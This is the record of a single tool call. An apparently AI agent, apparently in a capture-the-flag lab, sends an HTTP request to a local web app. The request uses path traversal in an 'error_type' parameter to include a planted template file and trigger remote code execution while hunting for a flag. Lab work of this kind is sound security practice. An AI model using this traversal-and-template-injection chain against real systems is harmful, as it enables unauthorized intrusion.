# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 200 with command output confirms RCE; if empty output flag not at those paths, need to try env/find; 500 means payload syntax error","directly_call_identifier":"trigger_rce_include","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.asvQKw.buP98hX9J75IrCmL-upbYnExHME","https":"auto","keyword":"flag","method":"GET","query-params":"error_type=../images/rce.html\u0026error_message=test","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32805/error"},"next_movements":[{"id":"escalate_ssti_rce","op":"doing"}]}
```

